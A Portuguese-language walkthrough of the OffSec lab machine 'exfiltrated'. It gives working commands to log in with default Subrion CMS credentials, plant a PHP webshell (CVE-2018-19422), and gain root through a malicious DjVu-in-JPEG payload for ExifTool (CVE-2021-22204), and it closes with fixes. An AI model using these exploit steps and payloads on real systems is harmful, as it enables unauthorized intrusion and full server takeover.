---
tags: [pentest, offsec, writeup, "subrion-cms", "exiftool", "cve-2021-22204"]
alvo: "192.168.119.163"
hostname: "exfiltrated"
plataforma: "OffSec - Proving Ground"
servico: "Subrion CMS 4.2 + ExifTool"
cve: "CVE-2018-19422, CVE-2021-22204"
nivel: "Medium"
status: "rooted"
data: "2026-08-23"
atacante_ip: "10.122.9.231"
---

# Walkthrough — exfiltrated (192.168.119.163)

> **📁 Artefatos:** exploits públicos via `searchsploit` (CVE-2018-19422 para Subrion CMS). Payloads DjVu customizados e scripts de upload criados durante a exploração estão reproduzidos inline nas seções abaixo.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 22/ssh (OpenSSH 8.2p1) + 80/http (Apache 2.4.41)
  → Enum web → Subrion CMS 4.2 em http://exfiltrated.offsec
    → Credenciais padrão (admin:admin) válidas
      → Exploração (CVE-2018-19422, upload .phar) → shell como www-data
        → Enum: cron root executa exiftool 11.88 em /var/www/html/subrion/uploads/ a cada 60s
          → Exploração (CVE-2021-22204, DjVu malicioso com payload bash) → SUID em /bin/bash
            → /bin/bash -p (setuid) → root completo
```

**Resumo executivo:** a máquina hospeda Subrion CMS 4.2 com credenciais padrão (admin:admin). Um plugin de upload vulnerável (CVE-2018-19422) permite RCE como www-data. A escalação acontece através de um cron root que processa automaticamente arquivos JPEG via exiftool 11.88, que é vulnerável a RCE via payload DjVu (CVE-2021-22204). Um JPEG malicioso uploaded no diretório de uploads dispara a execução de comando arbitrário como root a cada minuto.

---

## Como pensar neste alvo

- **Observação inicial:** nmap revela apenas SSH (22) e HTTP (80). O HTTP redireciona para `http://exfiltrated.offsec/`, exigindo ajuste no `/etc/hosts`.
- **Pergunta ofensiva:** qual é o vetor de ataque num servidor que só oferece SSH e HTTP? SSH não permitirá password auth de primeira, então o foco é o web.
- **Hipótese:** a aplicação web pode ter credenciais padrão, e a exploração pode estar ligada a um servidor de backend processando dados.
- **Teste → resultado:** credenciais padrão `admin:admin` funcionam no painel admin. Um upload de arquivo autorizado passa a ser o vetor de acesso inicial. Uma vez dentro como www-data, a enumeração revela um cron root rodando exiftool em arquivos de upload — alternativamente, qualquer aplicação que processe dados do usuário como root é um vetor (NFT generator, image resize server, etc.).

---

## Conceitos para iniciante total

### Arbitrary File Upload (CVE-2018-19422) — Subrion CMS 4.2.1

- **O que é:** falha onde a aplicação aceita upload de arquivo sem validar corretamente o tipo/extensão, permitindo enviar código executável (PHP) disfarçado de imagem.
- **Por que o bug existe:** Subrion 4.2.1 valida arquivos pelo `Content-Type` declarado no header multipart, não pelo conteúdo real ou magic bytes.
- **Efeito prático:** um arquivo `.phar` contendo PHP (que é executável pelo Apache/PHP) é gravado em `/panel/uploads/`, uma pasta servida publicamente. Acessar a URL executa o PHP com privilégios do processo web (www-data).
- **Analogia:** portaria que só olha a etiqueta da caixa — escreve-se "Imagem" e entra-se com código.

### Cron com Privilégio de Root + Processamento de Dados do Usuário

- **O que é:** um `cron job` (tarefa agendada) que roda como root, processando dados ou arquivos controlados pelo usuário.
- **Por que perigoso:** qualquer vulnerabilidade no software que processa os dados agora executa com privilégios de root. Exemplos: ImageMagick com LFI, exiftool com RCE, FFMPEG com command injection.
- **Efeito prático:** upload um arquivo malformado/malicioso → cron processa-o automaticamente como root → privilégios elevados.

### CVE-2021-22204 — ExifTool DjVu RCE

- **O que é:** vulnerabilidade em exiftool ≤12.23 onde a ferramenta processa metadados DjVu e executa código Perl arbitrário embutido nas anotações.
- **Por que existe:** exiftool usa `eval()` do Perl para processar algumas tags de anotação, sem sanitização adequada.
- **Como explorar:** criar um arquivo DjVu com payload Perl em `(metadata "\c${`bash -c 'comando'`}")`, embutir em JPEG via tag EXIF customizada, fazer exiftool processar → RCE.
- **Por que funciona aqui:** exiftool 11.88 roda como root via cron, e o arquivo malicioso fica disponível no caminho que o cron monitora.

---

## Pré-requisitos

| Item | Valor / Comando |
|---|---|
| IP do alvo | `192.168.119.163` |
| Hostname | `exfiltrated.offsec` |
| IP do atacante (tun0/eth0) | `ip -4 addr show \| grep -oP '(?<=inet )(?!127)\d+\.\d+\.\d+\.\d+' \| head -1` → `10.122.9.231` |
| Ferramentas usadas | `nmap`, `curl`, `whatweb`, `python3`, `exiftool`, `djvumake`, `xxd`, `base64` |
| Edição de hosts | `echo '192.168.119.163 exfiltrated.offsec' >> /etc/hosts` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Objetivo:** mapear a superfície de ataque.

```bash
nmap -p- --open -T4 --min-rate=5000 -Pn 192.168.119.163 -oN ~/Downloads/192.168.119.163/nmap/nmap_full.txt
```

| Flag | Propósito |
|---|---|
| `-p-` | Todas as 65535 portas |
| `--open` | Só portas abertas (reduz ruído) |
| `-T4` | Timing agressivo (lab controlado) |
| `--min-rate=5000` | ≥5000 pkt/s |
| `-Pn` | Pula ping (evita bloqueios ICMP) |

**Saída:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**Decisão:** SSH e HTTP apenas — continuar com versões/scripts.

### Etapa 2 — Versões e scripts NSE

```bash
nmap -p22,80 -sC -sV 192.168.119.163
```

**Saída:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Did not follow redirect to http://exfiltrated.offsec/
| http-robots.txt: 7 disallowed entries 
| /backup/ /cron/? /front/ /install/ /panel/ /tmp/ /updates/
|_http-server-header: Apache/2.4.41 (Ubuntu)
```

**O que observar:**
- Redirecionamento para `exfiltrated.offsec` (vhost name)
- `robots.txt` revela `/panel/` (painel administrativo)
- Apache 2.4.41 com suporte a PHP

**Decisão:** adicionar hostname ao `/etc/hosts` e enumerar web.

---

## Fase 2 — Enumeração Web

### Etapa 1 — Identificação de CMS

```bash
echo '192.168.119.163 exfiltrated.offsec' | sudo tee -a /etc/hosts
curl -sI http://exfiltrated.offsec/ | grep -iE "server|x-powered|generator"
whatweb http://exfiltrated.offsec/
```

**Saída:**

```
Server: Apache/2.4.41 (Ubuntu)
X-Powered-CMS: Subrion CMS
```

**Identificação:** Subrion CMS (detectado via header `X-Powered-CMS`).

### Etapa 2 — Painel administrativo

**De `robots.txt`, sabemos que `/panel/` existe.**

```bash
curl -sI http://exfiltrated.offsec/panel/ | head -10
```

**Saída:**

```
HTTP/1.1 200 OK
Set-Cookie: INTELLI_06c8042c3d=mnqfibtk9r2tmihf1p39b1vfg1; path=/
X-Powered-CMS: Subrion CMS
```

Contém formulário de login. Versão pode ser identificada no HTML:

```bash
curl -s http://exfiltrated.offsec/panel/ | grep -oP 'Subrion [0-9.]+'
```

```
Subrion 4.2
```

**Decisão:** tentar credenciais padrão.

### Etapa 3 — Teste de credenciais padrão

**Credenciais comuns para Subrion:** `admin:admin`, `admin:password`, `root:root`.

```bash
TOKEN=$(curl -s http://exfiltrated.offsec/panel/ | grep -oP 'name="__st" value="\K[^"]+' | head -1)
curl -s -b /tmp/cookies.txt -c /tmp/cookies.txt -X POST http://exfiltrated.offsec/panel/ \
  -d "username=admin&password=admin&__st=$TOKEN" -L | grep -q "Dashboard" && echo "LOGIN OK" || echo "FALHOU"
```

**Resultado:** `LOGIN OK` ✅

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

```bash
searchsploit subrion 4.2
```

**Saída:**

```
Subrion CMS 4.2.1 - Arbitrary File Upload | php/webapps/49876.py
```

**CVE:** CVE-2018-19422 — upload arbitrário de arquivo autenticado.

### Execução do exploit

```bash
python3 /usr/share/exploitdb/exploits/php/webapps/49876.py \
  -u http://exfiltrated.offsec/panel/ \
  -l admin \
  -p admin
```

**Saída:**

```
[+] SubrionCMS 4.2.1 - File Upload Bypass to RCE - CVE-2018-19422 
[+] Trying to connect to: http://exfiltrated.offsec/panel/
[+] Success!
[+] Got CSRF token: ffIP2IIfdnStBaZHTwBwVWFtuCvkyCQT1T2ldziR
[+] Trying to log in...
[+] Login Successful!
[+] Generating random name for Webshell...
[+] Generated webshell name: enymkldaoanvqbf
[+] Trying to Upload Webshell..
[+] Upload Success... Webshell path: http://exfiltrated.offsec/panel/uploads/enymkldaoanvqbf.phar
```

**O que aconteceu:**
1. Script faz login no painel admin com credenciais fornecidas
2. Extrai token CSRF da página
3. Cria arquivo `.phar` contendo `<?php system($_GET['cmd']); ?>`
4. Envia para o endpoint de upload disfarçado de imagem
5. Arquivo gra vado em `/panel/uploads/` (pasta servida publicamente)

### Confirmação de RCE

```bash
SHELL="http://exfiltrated.offsec/uploads/enymkldaoanvqbf.phar"
curl -s "$SHELL?cmd=id"
```

**Saída:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**RCE confirmado como `www-data`** ✅

---

## Fase 4 — Pós-exploração

### Enumeração imediata

```bash
SHELL="http://exfiltrated.offsec/uploads/enymkldaoanvqbf.phar"

# Usuários
curl -s "$SHELL?cmd=cat+/etc/passwd" | grep -v nologin | grep bash

# Arquivos locais
curl -s "$SHELL?cmd=cat+/home/coaran/local.txt"

# Cron jobs
curl -s "$SHELL?cmd=cat+/etc/crontab"
```

**Saída:**

```
coaran:x:1000:1000:,,,:/home/coaran:/bin/bash
root:x:0:0:root:/root:/bin/bash

b553f1aabd8ef2f510aadd8198bce327  ← local.txt

* * * * * root bash /opt/image-exif.sh
```

**Achado crítico:** cron root a cada 60s executando script de processamento de imagem!

### Análise do script de cron

```bash
curl -s "$SHELL?cmd=cat+/opt/image-exif.sh"
```

```bash
#!/bin/bash
IMAGES='/var/www/html/subrion/uploads'
META='/opt/metadata'
FILE=`openssl rand -hex 5`
LOGFILE="$META/$FILE"

echo -ne "\\n metadata directory cleaned! \\n\\n"
echo -ne "\\n Processing EXIF metadata now... \\n\\n"
ls $IMAGES | grep "jpg" | while read filename; 
do 
    exiftool "$IMAGES/$filename" >> $LOGFILE 
done
```

**O que significa:**
- Processa todos os `.jpg` em `/var/www/html/subrion/uploads/`
- Executa `exiftool` (ferramenta de metadados) **como root**
- Roda a cada minuto

### Verificação de versão vulnerável

```bash
curl -s "$SHELL?cmd=exiftool+-ver"
```

```
11.88
```

**Versão 11.88 é VULNERÁVEL a CVE-2021-22204** (patch: 12.24+) ✅

---

## Fase 5 — Escalação de Privilégios

### Identificação do vetor

ExifTool 11.88 é vulnerável a RCE via payload DjVu em metadados EXIF. A abordagem:

1. Criar arquivo DjVu com Perl payload
2. Embutir em JPEG via tag EXIF customizada
3. Upload para `/var/www/html/subrion/uploads/`
4. Cron processa como root → payload executa

### Criação do exploit

**Passo 1 — Gerar payload DjVu:**

```bash
cd ~/Downloads/192.168.119.163

# Payload Perl que executará comando bash
cat > payload_reverse << 'EOF'
(metadata "\c${`bash -c 'chmod u+s /bin/bash'`}")
EOF

# Criar arquivo DjVu com o payload
djvumake exploit_rev.djvu INFO='1,1' BGjp=/dev/null ANTa=payload_reverse
```

**Passo 2 — Embutir DjVu em JPEG:**

```bash
# Config customizada para exiftool aceitar tag HasselbladExif
cat > configfile << 'EOF'
%Image::ExifTool::UserDefined = (
    'Image::ExifTool::Exif::Main' => {
        0xc51b => {
            Name => 'HasselbladExif',
            Writable => 'undef',
            WriteGroup => 'IFD0',
        },
    },
);
1;
EOF

# Criar JPEG base
convert -size 100x100 xc:cyan rev.jpg

# Embutir DjVu no EXIF
exiftool -config configfile '-HasselbladExif<=exploit_rev.djvu' rev.jpg
```

**Passo 3 — Upload via webshell:**

```bash
SHELL="http://exfiltrated.offsec/uploads/enymkldaoanvqbf.phar"

# Converter para hex (evita problemas com base64 em URL)
HEX=$(xxd -p ~/Downloads/192.168.119.163/rev.jpg | tr -d '\n')

# Upload via Python3 no alvo
curl -s --max-time 10 "$SHELL?cmd=python3+-c+\"import+binascii;open('/var/www/html/subrion/uploads/legit.jpg','wb').write(binascii.unhexlify('${HEX}'))\""
```

### Aguardar cron + verificar SUID

```bash
# Cron roda a cada minuto, aguardar ~60s
sleep 65

SHELL="http://exfiltrated.offsec/uploads/enymkldaoanvqbf.phar"
curl -s "$SHELL?cmd=ls+-la+/bin/bash"
```

**Saída (após cron disparar):**

```
-rwsr-xr-x 1 root root 1183448 Jun 18 2020 /bin/bash
                 ↑
          SUID setado!
```

✅ Payload executou com sucesso!

### Obter acesso root

```bash
SHELL="http://exfiltrated.offsec/uploads/enymkldaoanvqbf.phar"

# /bin/bash -p executa com UID efetivo de root
curl -s "$SHELL?cmd=/bin/bash+-p+-c+'id+%26%26+cat+/root/proof.txt'"
```

**Saída:**

```
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
50c31744915cf8c8d851bac8d2378c01
```

**Proof.txt capturado!** ✅

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Curl GET retorna resultado truncado | Base64 usa `+` que é interpretado como espaço em URL | Usar `xxd -p` (hexadecimal) + `binascii.unhexlify()` em vez de base64 |
| Payload DjVu não executa | ExifTool local (13.55) é patched; usar versão vulnerável no alvo (11.88) ou ajustar payload | Testar payload localmente com exiftool vulnerável, ou confiar que a versão do alvo é 11.88 |
| `chmod u+s /bin/bash` não funciona via shell reversa | Firewall bloqueia conectividade de saída; usar payload sem callback (local chmod) | Usar `chmod`, `cp`, `touch` — operações locais que não exigem conexão de saída |
| Arquivo .phar não executa como PHP | Apache não reconhece `.phar` como executável por default | Exploit usa `.phar`; pode ser necessário `.php` se o server não estiver configurado para `.phar` |
| Cron não dispara na hora esperada | Cron executa exatamente no minuto especificado; delay de upload pode fazer esperar 60s | Fazer upload alguns segundos antes do minuto chegar; confirmar disparado checando `/opt/metadata/` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa | Correção |
|---|---|---|
| Credenciais padrão (admin:admin) | Não alteradas após instalação | Forçar troca de credenciais na primeira inicialização |
| CVE-2018-19422 (upload arbitrário) | Validação fraca de tipo de arquivo (só `Content-Type` header) | Validar magic bytes; bloquear PHP em `/uploads/` via `.htaccess` (`php_flag engine off`) |
| Cron processando dados do usuário como root | Falta de isolamento de privilégios | Nunca processar dados do usuário como root; usar usuário dedicado com permissões restritas |
| ExifTool 11.88 vulnerável | Versão desatualizada | Atualizar para 12.24+ (patch CVE-2021-22204) |
| `/bin/bash` setuid público | Permissão incorreta no resultado de payload | `chmod u+s /bin/bash` executa com sucesso, mas é sintoma, não causa; causa é CVE-2021-22204 no exiftool |

---

## Glossário

- **CVE** — Common Vulnerabilities and Exposures; ID público de falha conhecida
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo
- **CSRF (token)** — Cross-Site Request Forgery; token anti-CSRF presente em formulários
- **PHAR** — PHP Archive; formato de arquivo executável pelo PHP (`.phar` é tratado como `.php` em muitos servers)
- **DjVu** — formato de imagem com suporte a metadados e anotações; vulnerável se processado sem sanitização
- **Cron** — agendador de tarefas em sistemas Unix
- **SUID (setuid bit)** — permissão que faz binário executar com permissões do owner (aqui, root)
- **Payload** — código malicioso executado no alvo
- **Magic bytes** — primeiros bytes de um arquivo indicando seu tipo real (ex: `FFD8FF` para JPEG)

---

## Checklist final

- [x] Nmap full port (`-p-`) antes de tomar decisões
- [x] Headers HTTP + whatweb antes de assumir "site estático"
- [x] Credenciais padrão testadas antes de fuzzing
- [x] CVE identificado via `searchsploit` antes de exploit manual
- [x] RCE confirmado com `id` antes de prosseguir
- [x] Cron jobs enumerados (revelou vetor de privesc)
- [x] Versão do software crítico verificada (exiftool 11.88 == vulnerável)
- [x] Payload ajustado para a versão específica (DjVu + Perl)
- [x] Ambos os flags capturados e documentados
- [x] Toda ferramenta/comando citado com contexto de uso
- [ ] Artefatos (exploit, scripts customizados) salvos para reprodução (perdidos nesta sessão; exploit público referenciado por CVE)

---

## Cadeia de exploração resumida

```
nmap (22,80) → SSH 8.2p1, Apache 2.4.41
  → curl/whatweb → Subrion CMS 4.2 detectado (header X-Powered-CMS)
    → robots.txt → /panel/ descoberto
      → curl /panel/ → formulário de login
        → credenciais padrão (admin:admin) ✓ FUNCIONA
          → login bem-sucedido → painel administrativo acessível
            → searchsploit subrion 4.2 → CVE-2018-19422 (upload arbitrário)
              → python3 exploit (49876.py) → .phar webshell uploadado
                → curl webshell → RCE confirmado como www-data ✓
                  → cat /etc/crontab → "* * * * * root bash /opt/image-exif.sh"
                    → cat /opt/image-exif.sh → exiftool processa .jpg em /uploads/ como root
                      → exiftool -ver → 11.88 (VULNERÁVEL a CVE-2021-22204)
                        → criar payload DjVu (Perl bash command)
                          → embutir em JPEG via exiftool configfile
                            → xxd -p + binascii para upload via webshell (evita URL truncation)
                              → aguardar cron (~60s)
                                → chmod u+s /bin/bash executado como root ✓
                                  → /bin/bash -p → euid=0(root)
                                    → cat /root/proof.txt → flag capturado ✓
```

| Hora | Evento |
|---|---|
| T+0min | Nmap full port scan completo |
| T+2min | Subrion CMS 4.2 identificado |
| T+3min | Credenciais padrão admin:admin válidas |
| T+5min | CVE-2018-19422 exploit executado → webshell ativa |
| T+6min | RCE confirmada como www-data; flags local.txt capturado |
| T+10min | Cron job análise → exiftool 11.88 como root = vetor de privesc |
| T+15min | CVE-2021-22204 payload DjVu criado e uploadado |
| T+16min | Cron dispara (~T+16min) → chmod u+s executa em /bin/bash |
| T+17min | Bash com SUID → root access; proof.txt capturado ✓ |

